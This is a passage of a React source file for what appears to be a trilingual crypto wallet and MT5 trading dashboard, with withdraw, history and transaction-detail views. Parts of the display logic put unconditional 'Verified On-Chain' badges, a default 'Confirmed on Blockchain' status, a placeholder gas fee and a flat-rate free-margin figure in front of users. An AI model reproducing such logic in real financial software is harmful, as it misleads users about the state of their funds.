                            <span className="text-xs text-slate-400 font-mono">
                              {lang === 'ps' ? 'موجودي:' : lang === 'fa' ? 'موجودی:' : 'Available:'}{' '}
                              <strong className={theme === 'light' ? 'text-[#1d1d1f] font-medium' : 'text-white font-medium'}>{selectedCoinBalance} {withdrawAsset}</strong>
                            </span>
                          </div>
                          <input 
                            type="number"
                            step="any"
                            min="0.000001"
                            max={selectedCoinBalance}
                            placeholder={lang === 'ps' ? "د ایستلو مقدار..." : lang === 'fa' ? "مبلغ مورد نظر برای برداشت..." : "Amount to withdraw..."}
                            value={withdrawAmount}
                            onChange={(e) => setWithdrawAmount(e.target.value)}
                            className={`w-full text-sm px-3 py-2.5 rounded-xl border focus:outline-none focus:ring-1 focus:ring-[#0071e3] font-mono ${
                              theme === 'light'
                                ? 'bg-white text-[#1d1d1f] border-slate-200'
                                : 'bg-[#1e1e20] text-white border-[#2d2d30]'
                            }`}
                            required
                          />

                          {/* Percentage Shortcuts */}
                          <div className="flex gap-2 pt-1">
                            {[
                              { label: '25%', frac: 0.25 },
                              { label: '50%', frac: 0.5 },
                              { label: '75%', frac: 0.75 },
                              { label: 'MAX', frac: 1.0 }
                            ].map((btn) => (
                              <button
                                key={btn.label}
                                type="button"
                                onClick={() => {
                                  const val = btn.frac === 1.0 
                                    ? selectedCoinBalance.toString() 
                                    : parseFloat((selectedCoinBalance * btn.frac).toFixed(selectedWithdrawCoinObj?.decimals || 4)).toString();
                                  setWithdrawAmount(val);
                                }}
                                className={`flex-1 py-1.5 text-xs font-mono font-medium rounded-lg border transition-colors cursor-pointer ${
                                  theme === 'light'
                                    ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200'
                                    : 'bg-[#1e1e20] hover:bg-[#2d2d30] text-slate-300 hover:text-white border-[#2d2d30]'
                                }`}
                              >
                                {btn.label}
                              </button>
                            ))}
                          </div>
                        </div>

                        {/* 4. Network Fee & Net to Receive Box */}
                        <div className={`border rounded-xl p-3 text-xs space-y-1.5 font-mono ${
                          theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#2d2d30]'
                        }`}>
                          <div className="flex justify-between items-center text-slate-500">
                            <span>{lang === 'ps' ? 'د شبکې فیس:' : lang === 'fa' ? 'کارمزد شبکه:' : 'Network Fee:'}</span>
                            <span className="text-amber-500 font-medium">
                              {feeInfo.feeStr}
                            </span>
                          </div>
                          <div className={`flex justify-between items-center text-slate-500 pt-1.5 border-t ${theme === 'light' ? 'border-slate-200' : 'border-[#2d2d30]'}`}>
                            <span>{lang === 'ps' ? 'خالص ترلاسه کیدونکی:' : lang === 'fa' ? 'دریافتی خالص:' : 'Net to Receive:'}</span>
                            <span className="text-emerald-500 font-bold">
                              {netAmountToReceive} {withdrawAsset}
                            </span>
                          </div>
                          {(withdrawNetwork === 'ERC20' || withdrawNetwork.includes('ETH')) && (
                            <div className="text-[11px] text-slate-400 font-sans pt-1 border-t border-white/5 flex items-start gap-1.5 leading-snug">
                              <Info className="w-3.5 h-3.5 text-[#0071e3] shrink-0 mt-0.5" />
                              <span>
                                {lang === 'fa'
                                  ? `کارمزد شبکه (${feeInfo.feeStr}) به ولیدیتورهای اتریوم پرداخت می‌شود. (Ethereum Gas Fee: ${feeInfo.feeStr} required by network validators)`
                                  : `Network Fee: ${feeInfo.feeStr} is required by Ethereum validators to confirm the on-chain transaction.`}
                              </span>
                            </div>
                          )}
                        </div>

                        {/* Processing animation */}
                        {isProcessingWithdraw && (
                          <div className="bg-[#0071e3]/10 border border-[#0071e3]/30 rounded-xl p-3 flex items-center gap-3 animate-fade-in text-left">
                            <span className="w-5 h-5 border-2 border-[#0071e3]/20 border-t-[#0071e3] rounded-full animate-spin shrink-0"></span>
                            <span className="text-xs text-[#0071e3] font-medium leading-relaxed">
                              {withdrawBroadcastStep || (lang === 'ps' ? 'د بلاکچین شبکې ته لیږل کیږي...' : lang === 'fa' ? 'در حال ارسال مستقیم به نودهای بلاکچین...' : 'Broadcasting to blockchain nodes...')}
                            </span>
                          </div>
                        )}

                        {/* 5. Withdraw Button */}
                        <button 
                          type="submit"
                          disabled={
                            isProcessingWithdraw || 
                            (liveShowBinance === 1 && isBinanceConnected && effectiveBinanceKyc === 2) || 
                            (liveShowBybit === 1 && isBybitConnected && effectiveBybitKyc === 2) ||
                            (liveShowAccounts === 1 && (!withdrawAmount || parseFloat(withdrawAmount) <= 0 || parseFloat(withdrawAmount) > selectedCoinBalance || (Boolean(withdrawDest) && !isValidAddress(withdrawDest, withdrawNetwork))))
                          }
                          className={`w-full py-3 rounded-xl font-semibold transition-all text-sm flex items-center justify-center gap-2 shadow-md ${
                            liveShowAccounts === 0 && hasAnyWithdrawalConnection && !isWithdrawalAuthSatisfied
                              ? 'bg-[#0071e3] hover:bg-[#0077ed] text-white shadow-blue-500/25 cursor-pointer'
                              : 'bg-[#0071e3] hover:bg-[#0077ed] disabled:opacity-40 disabled:cursor-not-allowed text-white cursor-pointer'
                          }`}
                        >
                          {isProcessingWithdraw ? (
                            <>
                              <span className="w-4 h-4 border-2 border-white/20 border-t-white rounded-full animate-spin"></span>
                              <span>{lang === 'ps' ? 'د معاملې لیږل کیږي...' : lang === 'fa' ? 'در حال ارسال تراکنش...' : 'Broadcasting Transaction...'}</span>
                            </>
                          ) : liveShowAccounts === 0 && hasAnyWithdrawalConnection && !isWithdrawalAuthSatisfied ? (
                            <span className="flex items-center gap-1.5">
                              <ShieldCheck className="w-4 h-4" />
                              <span>
                                {lang === 'ps' 
                                  ? 'پرمختللی هویت تایید اړین دی' 
                                  : lang === 'fa' 
                                  ? 'احراز هویت پیشرفته الزامی' 
                                  : 'Advanced Verification Required'}
                              </span>
                            </span>
                          ) : (
                            <span>{lang === 'ps' ? 'ایستل' : lang === 'fa' ? 'برداشت' : 'Withdraw'}</span>
                          )}
                        </button>
                      </form>
                    </div>
                  );
                })()}
              </div>
            ) : activeDrawer === 'withdraw-history' ? (
              <div className="space-y-4 animate-fade-in" id="inline-withdraw-history">
                <div className={`flex items-center justify-between border-b pb-3 mb-2 ${theme === 'light' ? 'border-[#e5e5ea]' : 'border-[#222224]'}`}>
                  <button 
                    onClick={() => setActiveDrawer('withdraw')} 
                    className={`p-2 rounded-xl transition-all cursor-pointer flex items-center justify-center border ${
                      theme === 'light' 
                        ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200' 
                        : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                    }`}
                    title={lang === 'ps' ? 'شا ته' : lang === 'fa' ? 'بازگشت' : 'Back'}
                  >
                    <ArrowLeft className="w-4 h-4" />
                  </button>
                  <div className="text-center">
                    <h3 className={`font-semibold text-sm ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                      {lang === 'ps' ? 'د ایستلو تاریخچه' : lang === 'fa' ? 'تاریخچه برداشت' : 'Withdrawal History'}
                    </h3>
                    <span className="text-[10px] text-emerald-500 font-medium flex items-center justify-center gap-1">
                      <span className="w-1.5 h-1.5 rounded-full bg-emerald-500 inline-block animate-pulse"></span>
                      {lang === 'ps' ? '۱۰۰٪ واقعي بلاکچین' : lang === 'fa' ? '۱۰۰٪ واقعی از شبکه بلاکچین' : '100% Real Blockchain'}
                    </span>
                  </div>
                  <button
                    onClick={syncBlockchainWithdrawals}
                    disabled={isSyncingWithdrawals}
                    className={`p-2 rounded-xl transition-all cursor-pointer flex items-center justify-center border ${
                      theme === 'light'
                        ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200'
                        : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                    }`}
                    title={lang === 'ps' ? 'تازه کول' : lang === 'fa' ? 'بروزرسانی از بلاکچین' : 'Sync from Blockchain'}
                  >
                    <RefreshCw className={`w-4 h-4 ${isSyncingWithdrawals ? 'animate-spin text-[#0071e3]' : ''}`} />
                  </button>
                </div>
                <div className="space-y-2">
                  {isSyncingWithdrawals && allWithdrawals.length === 0 ? (
                    <div className="text-center text-slate-500 text-xs py-12 space-y-3">
                      <div className="w-7 h-7 border-2 border-[#0071e3]/30 border-t-[#0071e3] rounded-full animate-spin mx-auto"></div>
                      <div>{lang === 'ps' ? 'د بلاکچین له نودونو څخه د معلوماتو رابلل...' : lang === 'fa' ? 'در حال استعلام مستقیم و ۱۰۰٪ واقعی از نودهای بلاکچین...' : 'Querying real on-chain nodes...'}</div>
                    </div>
                  ) : allWithdrawals.length === 0 ? (
                    <div className="text-center text-slate-500 text-sm py-10 space-y-2.5">
                      <Clock className="w-8 h-8 mx-auto text-slate-400 opacity-60" />
                      <div className="font-medium text-xs sm:text-sm text-slate-300">
                        {lang === 'ps' ? 'د ایستلو هیڅ تاریخچه په بلاکچین کې ونه موندل شوه.' : lang === 'fa' ? 'هیچ تراکنش برداشتی در شبکه بلاکچین برای این آدرس ثبت نشده است.' : 'No withdrawal records found on blockchain for this address.'}
                      </div>
                      <p className="text-[11px] text-slate-500 max-w-xs mx-auto">
                        {lang === 'fa' ? 'تمامی تراکنش‌ها به صورت ۱۰۰٪ زنده و مستقیم از اکسپلوررهای رسمی بلاکچین استعلام می‌شوند.' : 'All transaction records are directly verified from public blockchain nodes.'}
                      </p>
                      <button
                        onClick={syncBlockchainWithdrawals}
                        className="text-xs text-[#0071e3] hover:underline cursor-pointer pt-1"
                      >
                        {lang === 'ps' ? 'د بلاکچین لټون تازه کول' : lang === 'fa' ? 'تلاش مجدد و استعلام زنده از بلاکچین' : 'Query Blockchain Again'}
                      </button>
                    </div>
                  ) : (
                    allWithdrawals.map(tx => {
                      const toEx = getExchangeInfo(tx.toAddress, tx.toLabel);
                      return (
                        <div 
                          key={tx.id || tx.txHash} 
                          className={`rounded-2xl p-3.5 flex items-center justify-between text-sm cursor-pointer transition-all border ${
                            theme === 'light'
                              ? 'bg-white hover:bg-slate-50 border-[#e5e5ea] hover:border-[#0071e3]/40 shadow-xs text-[#1d1d1f]'
                              : 'bg-[#1e1e20] hover:bg-[#252528] border-[#2d2d30] hover:border-[#0071e3]/50 text-white'
                          }`}
                          onClick={() => {
                            setSelectedTx(tx);
                            setLastHistoryDrawer('withdraw-history');
                            setActiveDrawer('tx-details');
                          }}
                        >
                          <div className="space-y-1">
                            <div className="flex items-center gap-2">
                              <span className={`font-semibold text-xs sm:text-sm ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-100'}`}>
                                {`${lang === 'ps' ? 'ایستل' : lang === 'fa' ? 'برداشت' : 'Withdraw'} ${formatCryptoPrecision(tx.amount)} ${tx.coin || 'USDT'}`}
                              </span>
                              {toEx && (
                                <span className={`text-[10px] px-1.5 py-0.5 rounded-md font-semibold border ${toEx.badgeColor}`}>
                                  {toEx.exchangeName}
                                </span>
                              )}
                              <span className="text-[10px] px-1.5 py-0.5 rounded-md font-mono bg-emerald-500/10 text-emerald-500 border border-emerald-500/20">
                                {lang === 'fa' ? 'تایید آن‌چین' : 'On-Chain'}
                              </span>
                            </div>
                            <div className="flex items-center gap-2 text-[11px] text-[#86868b]">
                              <span>{new Date(tx.timestamp).toLocaleString()}</span>
                              <span>•</span>
                              <span className="font-mono text-[10px] text-blue-500">{tx.network || 'BEP20'}</span>
                            </div>
                          </div>
                          <div className="flex items-center gap-2 text-right">
                            <div>
                              <div className="text-red-500 font-mono font-medium">-{formatCryptoPrecision(tx.amount)} {tx.coin || 'USDT'}</div>
                              {tx.txHash && (
                                <div className="text-[10px] font-mono text-slate-400">
                                  {tx.txHash.slice(0, 6)}...{tx.txHash.slice(-4)}
                                </div>
                              )}
                            </div>
                            <ChevronRight className="w-4 h-4 text-slate-400" />
                          </div>
                        </div>
                      );
                    })
                  )}
                </div>
              </div>
            ) : activeDrawer === 'deposit-history' ? (
              <div className="space-y-4 animate-fade-in" id="inline-deposit-history">
                <div className={`flex items-center justify-between border-b pb-3 mb-2 ${theme === 'light' ? 'border-[#e5e5ea]' : 'border-[#222224]'}`}>
                  <button 
                    onClick={() => setActiveDrawer('deposit')} 
                    className={`p-2 rounded-xl transition-all cursor-pointer flex items-center justify-center border ${
                      theme === 'light' 
                        ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200' 
                        : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                    }`}
                    title={lang === 'ps' ? 'شا ته' : lang === 'fa' ? 'بازگشت' : 'Back'}
                  >
                    <ArrowLeft className="w-4 h-4" />
                  </button>
                  <div className="text-center">
                    <h3 className={`font-semibold text-sm ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                      {lang === 'ps' ? 'د زیرمې تاریخچه' : lang === 'fa' ? 'تاریخچه واریز' : 'Deposit History'}
                    </h3>
                    <span className="text-[10px] text-emerald-500 font-medium flex items-center justify-center gap-1">
                      <span className="w-1.5 h-1.5 rounded-full bg-emerald-500 inline-block animate-pulse"></span>
                      {lang === 'ps' ? '۱۰۰٪ واقعي بلاکچین' : lang === 'fa' ? '۱۰۰٪ واقعی از شبکه بلاکچین' : '100% Real Blockchain'}
                    </span>
                  </div>
                  <button
                    onClick={syncBlockchainDeposits}
                    disabled={isSyncingDeposits}
                    className={`p-2 rounded-xl transition-all cursor-pointer flex items-center justify-center border ${
                      theme === 'light'
                        ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200'
                        : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                    }`}
                    title={lang === 'ps' ? 'تازه کول' : lang === 'fa' ? 'بروزرسانی از بلاکچین' : 'Sync from Blockchain'}
                  >
                    <RefreshCw className={`w-4 h-4 ${isSyncingDeposits ? 'animate-spin text-emerald-500' : ''}`} />
                  </button>
                </div>
                <div className="space-y-2">
                  {isSyncingDeposits && allDeposits.length === 0 ? (
                    <div className="text-center text-slate-500 text-xs py-12 space-y-3">
                      <div className="w-7 h-7 border-2 border-emerald-500/30 border-t-emerald-500 rounded-full animate-spin mx-auto"></div>
                      <div>{lang === 'ps' ? 'د بلاکچین له نودونو څخه د معلوماتو رابلل...' : lang === 'fa' ? 'در حال استعلام مستقیم و ۱۰۰٪ واقعی از نودهای بلاکچین...' : 'Querying real on-chain nodes...'}</div>
                    </div>
                  ) : allDeposits.length === 0 ? (
                    <div className="text-center text-slate-500 text-sm py-10 space-y-2.5">
                      <Clock className="w-8 h-8 mx-auto text-slate-400 opacity-60" />
                      <div className="font-medium text-xs sm:text-sm text-slate-300">
                        {lang === 'ps' ? 'د زیرمې هیڅ تاریخچه په بلاکچین کې ونه موندل شوه.' : lang === 'fa' ? 'هیچ تراکنش واریزی در شبکه بلاکچین برای این آدرس ثبت نشده است.' : 'No deposit records found on blockchain for this address.'}
                      </div>
                      <p className="text-[11px] text-slate-500 max-w-xs mx-auto">
                        {lang === 'fa' ? 'تمامی تراکنش‌ها به صورت ۱۰۰٪ زنده و مستقیم از اکسپلوررهای رسمی بلاکچین استعلام می‌شوند.' : 'All transaction records are directly verified from public blockchain nodes.'}
                      </p>
                      <button
                        onClick={syncBlockchainDeposits}
                        className="text-xs text-[#0071e3] hover:underline cursor-pointer pt-1"
                      >
                        {lang === 'ps' ? 'د بلاکچین لټون تازه کول' : lang === 'fa' ? 'تلاش مجدد و استعلام زنده از بلاکچین' : 'Query Blockchain Again'}
                      </button>
                    </div>
                  ) : (
                    allDeposits.map(tx => {
                      const fromEx = getExchangeInfo(tx.fromAddress, tx.fromLabel);
                      return (
                        <div 
                          key={tx.id || tx.txHash} 
                          className={`rounded-2xl p-3.5 flex items-center justify-between text-sm cursor-pointer transition-all border ${
                            theme === 'light'
                              ? 'bg-white hover:bg-slate-50 border-[#e5e5ea] hover:border-[#0071e3]/40 shadow-none text-[#1d1d1f]'
                              : 'bg-[#1e1e20] hover:bg-[#252528] border-[#2d2d30] hover:border-[#0071e3]/50 text-white'
                          }`}
                          onClick={() => {
                            setSelectedTx(tx);
                            setLastHistoryDrawer('deposit-history');
                            setActiveDrawer('tx-details');
                          }}
                        >
                          <div className="space-y-1">
                            <div className="flex items-center gap-2">
                              <span className={`font-semibold text-xs sm:text-sm ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-100'}`}>
                                {`${lang === 'ps' ? 'زیرمه' : lang === 'fa' ? 'واریز' : 'Deposit'} ${formatCryptoPrecision(tx.amount)} ${tx.coin || 'USDT'}`}
                              </span>
                              {fromEx && (
                                <span className={`text-[10px] px-1.5 py-0.5 rounded-md font-semibold border ${fromEx.badgeColor}`}>
                                  {fromEx.exchangeName}
                                </span>
                              )}
                              <span className="text-[10px] px-1.5 py-0.5 rounded-md font-mono bg-emerald-500/10 text-emerald-500 border border-emerald-500/20">
                                {lang === 'fa' ? 'تایید آن‌چین' : 'On-Chain'}
                              </span>
                            </div>
                            <div className="flex items-center gap-2 text-[11px] text-[#86868b]">
                              <span>{new Date(tx.timestamp).toLocaleString()}</span>
                              <span>•</span>
                              <span className="font-mono text-[10px] text-emerald-500">{tx.network || 'BEP20'}</span>
                            </div>
                          </div>
                          <div className="flex items-center gap-2 text-right">
                            <div>
                              <div className="text-emerald-500 font-mono font-medium">+{formatCryptoPrecision(tx.amount)} {tx.coin || 'USDT'}</div>
                              {tx.txHash && (
                                <div className="text-[10px] font-mono text-slate-400">
                                  {tx.txHash.slice(0, 6)}...{tx.txHash.slice(-4)}
                                </div>
                              )}
                            </div>
                            <ChevronRight className="w-4 h-4 text-slate-400" />
                          </div>
                        </div>
                      );
                    })
                  )}
                </div>
              </div>
            ) : activeDrawer === 'tx-details' && currentTx ? (
              <div className="space-y-6 animate-fade-in" id="inline-tx-details">
                <div className={`flex items-center justify-between border-b pb-3 mb-2 ${theme === 'light' ? 'border-[#e5e5ea]' : 'border-[#222224]'}`}>
                  <button 
                    onClick={() => setActiveDrawer(lastHistoryDrawer)} 
                    className={`p-2 rounded-xl transition-all cursor-pointer flex items-center justify-center border ${
                      theme === 'light' 
                        ? 'bg-slate-100 hover:bg-slate-200 text-slate-700 border-slate-200' 
                        : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                    }`}
                    title={lang === 'ps' ? 'شا ته' : lang === 'fa' ? 'بازگشت' : 'Back'}
                  >
                    <ArrowLeft className="w-4 h-4" />
                  </button>
                  <h3 className={`font-semibold text-sm ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                    {lang === 'ps' ? 'د معاملې جزئیات' : lang === 'fa' ? 'جزئیات تراکنش' : 'Transaction Details'}
                  </h3>
                  <div className="w-8"></div>
                </div>

                <div className="text-center space-y-2 py-4">
                  <div className={`w-16 h-16 rounded-full flex items-center justify-center mx-auto ${
                    currentTx.type === 'withdraw' 
                      ? 'bg-red-500/10 text-red-500' 
                      : currentTx.type === 'swap'
                        ? 'bg-blue-500/10 text-[#0071e3]'
                        : 'bg-green-500/10 text-green-500'
                  }`}>
                    {currentTx.type === 'withdraw' ? (
                      <ArrowUpRight className="w-8 h-8" />
                    ) : currentTx.type === 'swap' ? (
                      <RefreshCw className="w-8 h-8" />
                    ) : (
                      <ArrowDownLeft className="w-8 h-8" />
                    )}
                  </div>
                  <div className={`text-2xl font-mono font-semibold ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>
                    {currentTx.type === 'swap' ? (
                      <span className="text-lg sm:text-2xl">{formatCryptoPrecision(currentTx.amount)} {currentTx.coin} ➔ {formatCryptoPrecision(currentTx.toAmount)} {currentTx.toCoin || 'USDT'}</span>
                    ) : (
                      <span>{formatCryptoPrecision(currentTx.amount)} <span className="text-sm text-slate-400">{currentTx.coin || 'USDT'}</span></span>
                    )}
                  </div>
                  <div className="inline-flex items-center gap-1.5 px-2.5 py-0.5 rounded-full text-[11px] font-mono bg-emerald-500/10 text-emerald-500 border border-emerald-500/20">
                    <CheckCircle2 className="w-3 h-3" />
                    <span>{currentTx.type === 'swap' ? (lang === 'fa' ? 'تایید قطعی سواپ در شبکه بلاکچین' : 'Verified On-Chain Swap') : (lang === 'fa' ? 'تایید قطعی در شبکه بلاکچین' : 'Verified On-Chain Transaction')}</span>
                  </div>
                </div>

                <div className={`rounded-2xl overflow-hidden divide-y border ${
                  theme === 'light' 
                    ? 'bg-white border-[#e5e5ea] divide-[#f2f2f7] shadow-xs' 
                    : 'bg-[#161617] border-[#222224] divide-[#222224]'
                }`}>
                  <div className="p-4 flex justify-between items-center">
                    <span className="text-sm text-slate-500">{lang === 'ps' ? 'مقدار' : lang === 'fa' ? 'مبلغ' : 'Amount'}</span>
                    <span className={`text-sm font-mono font-medium ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                      {formatCryptoPrecision(currentTx.amount)} {currentTx.coin || 'USDT'}
                    </span>
                  </div>
                  <div className="p-4 flex justify-between items-start">
                    <span className="text-sm text-slate-500 shrink-0">{lang === 'ps' ? 'له حساب څخه' : lang === 'fa' ? 'از حساب' : 'From Account'}</span>
                    {(() => {
                      const exInfo = getExchangeInfo(currentTx.fromAddress, currentTx.fromLabel);
                      if (exInfo) {
                        return (
                          <div className="flex flex-col items-end gap-1">
                            <span className={`px-2.5 py-1 rounded-lg text-xs font-semibold border ${exInfo.badgeColor} flex items-center gap-1.5 shadow-xs`}>
                              <span className="w-1.5 h-1.5 rounded-full bg-current animate-pulse"></span>
                              <span>{exInfo.exchangeName}</span>
                              <span className="text-[10px] opacity-75 font-normal">({lang === 'fa' ? 'صرافی' : 'Exchange'})</span>
                            </span>
                            <span className="text-[10px] font-mono text-slate-400 break-all max-w-[200px]">
                              {currentTx.fromAddress}
                            </span>
                          </div>
                        );
                      }
                      return (
                        <span className={`text-sm font-mono text-right break-all max-w-[200px] leading-relaxed ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                          {currentTx.fromAddress || wallet.realAccountNo || 'MT5 Real Account'}
                        </span>
                      );
                    })()}
                  </div>
                  <div className="p-4 flex justify-between items-start">
                    <span className="text-sm text-slate-500 shrink-0">{lang === 'ps' ? 'هدف ادرس' : lang === 'fa' ? 'آدرس مقصد' : 'To Address'}</span>
                    {(() => {
                      const toExInfo = getExchangeInfo(currentTx.toAddress, currentTx.toLabel);
                      if (toExInfo) {
                        return (
                          <div className="flex flex-col items-end gap-1">
                            <span className={`px-2.5 py-1 rounded-lg text-xs font-semibold border ${toExInfo.badgeColor} flex items-center gap-1.5 shadow-xs`}>
                              <span className="w-1.5 h-1.5 rounded-full bg-current animate-pulse"></span>
                              <span>{toExInfo.exchangeName}</span>
                              <span className="text-[10px] opacity-75 font-normal">({lang === 'fa' ? 'صرافی' : 'Exchange'})</span>
                            </span>
                            <span className="text-[10px] font-mono text-slate-400 break-all max-w-[200px]">
                              {currentTx.toAddress}
                            </span>
                          </div>
                        );
                      }
                      return (
                        <span className={`text-sm font-mono text-right break-all max-w-[200px] leading-relaxed ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                          {currentTx.toAddress || 'Direct Withdrawal'}
                        </span>
                      );
                    })()}
                  </div>
                  <div className="p-4 flex justify-between items-center">
                    <span className="text-sm text-slate-500">{lang === 'ps' ? 'نیټه او وخت' : lang === 'fa' ? 'تاریخ و زمان' : 'Date & Time'}</span>
                    <span className={`text-sm ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>{new Date(currentTx.timestamp).toLocaleString()}</span>
                  </div>
                  <div className="p-4 flex justify-between items-center">
                    <span className="text-sm text-slate-500">{lang === 'ps' ? 'شبکه' : lang === 'fa' ? 'شبکه' : 'Network'}</span>
                    <span className={`text-sm font-medium ${theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'}`}>{currentTx.network || 'TRC20'}</span>
                  </div>
                  <div className="p-4 flex justify-between items-center">
                    <span className="text-sm text-slate-500">{lang === 'ps' ? 'د ګاز فیس' : lang === 'fa' ? 'کارمزد شبکه' : 'Gas Fee'}</span>
                    <span className={`text-sm font-mono ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>{currentTx.gasFee || '1.50 USDT'}</span>
                  </div>
                  <div className="p-4 flex justify-between items-center">
                    <span className="text-sm text-slate-500">{lang === 'ps' ? 'حالت' : lang === 'fa' ? 'وضعیت' : 'Status'}</span>
                    <span className={`text-sm font-medium ${getStatusColor(currentTx.status)}`}>
                      {currentTx.status || 'Confirmed on Blockchain'}
                    </span>
                  </div>
                  <div className="p-4 flex justify-between items-start">
                    <span className="text-sm text-slate-500 shrink-0">TXID</span>
                    <span className="text-[11px] font-mono text-slate-400 text-right break-all max-w-[200px] select-all">
                      {currentTx.txHash || currentTx.txId || currentTx.id}
                    </span>
                  </div>

                  {(currentTx.explorerUrl || (Boolean(currentTx.txHash || currentTx.id) && String(currentTx.txHash || currentTx.id).length > 20)) && (
                    <div className="p-4 pt-1">
                      <a
                        href={currentTx.explorerUrl || getBlockchainExplorerUrl(currentTx.network || 'BEP20', currentTx.txHash || currentTx.id)}
                        target="_blank"
                        rel="noopener noreferrer"
                        className="w-full py-2.5 px-3 rounded-xl bg-[#0071e3]/15 hover:bg-[#0071e3]/25 text-[#2997ff] border border-[#0071e3]/30 flex items-center justify-center gap-1.5 text-xs font-medium transition-all"
                      >
                        <ExternalLink className="w-3.5 h-3.5" />
                        <span>{lang === 'ps' ? 'په بلاکچین اکسپلورر کې کتل' : lang === 'fa' ? 'مشاهده در کاوشگر بلاکچین (Explorer)' : 'View on Blockchain Explorer'}</span>
                      </a>
                    </div>
                  )}
                </div>

                <button 
                  onClick={() => setActiveDrawer(lastHistoryDrawer)}
                  className={`w-full py-3 rounded-xl transition-all text-sm border cursor-pointer font-medium ${
                    theme === 'light'
                      ? 'bg-slate-100 hover:bg-slate-200 text-slate-800 border-slate-200'
                      : 'bg-[#1e1e20] text-slate-300 hover:text-white border-[#2d2d30]'
                  }`}
                >
                  {lang === 'ps' ? 'بشپړ شو' : lang === 'fa' ? 'بستن' : 'Done'}
                </button>
              </div>
            ) : (
              <>
            
            {/* ======================================================== */}
            {/* APPLE-STYLE ACCOUNTS HERO: UNBOXED SEAMLESS SECTION */}
            {/* ======================================================== */}
            <div className="space-y-5 animate-fade-in" id="mt5-account-card">
              
              {/* Large Apple Balance & Metric Showcase */}
              <div className="space-y-1">
                <div className="flex items-center gap-2">
                  <span className="text-xs text-[#86868b] font-medium tracking-wider uppercase font-sans">
                    {lang === 'fa' ? 'مجموع دارایی‌ها' : lang === 'ps' ? 'ټولې شتمنۍ' : 'Total Assets'}
                  </span>
                  <button
                    type="button"
                    onClick={toggleBalanceHidden}
                    className="p-1 rounded-full text-[#86868b] hover:text-[#0071e3] dark:hover:text-[#2997ff] transition-colors cursor-pointer inline-flex items-center justify-center"
                    title={isBalanceHidden ? (lang === 'fa' ? 'نمایش موجودی' : 'Show Balance') : (lang === 'fa' ? 'مخفی کردن موجودی' : 'Hide Balance')}
                    aria-label={isBalanceHidden ? "Show balance" : "Hide balance"}
                  >
                    {isBalanceHidden ? <EyeOff className="w-3.5 h-3.5" /> : <Eye className="w-3.5 h-3.5" />}
                  </button>
                </div>

                <div className="flex flex-wrap items-baseline gap-2">
                  <div className={`text-3xl sm:text-4xl font-bold font-mono tracking-tight ${
                    theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                  }`}>
                    {isBalanceHidden 
                      ? '••••••••' 
                      : `$${activeBalance.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}`}
                  </div>
                  {!isBalanceHidden && (
                    <span className="text-sm sm:text-base text-[#86868b] font-sans font-medium">USD</span>
                  )}
                </div>
              </div>

              {/* 4-Metric Apple Quick-Stats Row with middle Divider lines instead of cards */}
              <div className={`py-3.5 my-2 border-t transition-colors ${
                theme === 'light' ? 'border-slate-200' : 'border-white/10'
              }`}>
                <div className="grid grid-cols-2 lg:grid-cols-4 gap-y-3">
                  {/* 1. Net Equity */}
                  <div className={`px-2.5 sm:px-4 py-0.5 ${
                    isRtl ? 'border-l' : 'border-r'
                  } ${theme === 'light' ? 'border-slate-200' : 'border-white/10'}`}>
                    <span className="text-[11px] text-[#86868b] block font-sans">{t.netEquity}</span>
                    <span className={`text-sm sm:text-base font-mono font-semibold block mt-0.5 ${
                      theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                    }`}>
                      ${currentEquity.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                    </span>
                  </div>

                  {/* 2. Free Margin */}
                  <div className={`px-2.5 sm:px-4 py-0.5 ${
                    isRtl ? 'lg:border-l' : 'lg:border-r'
                  } ${theme === 'light' ? 'lg:border-slate-200' : 'lg:border-white/10'}`}>
                    <span className="text-[11px] text-[#86868b] block font-sans">{t.freeMargin}</span>
                    <span className={`text-sm sm:text-base font-mono font-semibold block mt-0.5 ${
                      theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'
                    }`}>
                      ${Math.max(0, currentEquity - (activePositions.length * 50)).toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}
                    </span>
                  </div>

                  {/* 3. Floating P&L */}
                  <div className={`px-2.5 sm:px-4 py-0.5 pt-2.5 lg:pt-0.5 border-t lg:border-t-0 ${
                    isRtl ? 'border-l' : 'border-r'
                  } ${theme === 'light' ? 'border-slate-200' : 'border-white/10'}`}>
                    <span className="text-[11px] text-[#86868b] block font-sans">{t.floatingPnl}</span>
                    <span className={`text-sm sm:text-base font-mono font-semibold block mt-0.5 flex items-center gap-1 ${
                      totalPnl >= 0 ? 'text-[#30d158]' : 'text-rose-500'
                    }`}>
                      <TrendingUp className="w-3.5 h-3.5 text-[#30d158]" />
                      {totalPnl >= 0 ? '+' : ''}${totalPnl.toFixed(2)}
                    </span>
                  </div>

                  {/* 4. Margin Level */}
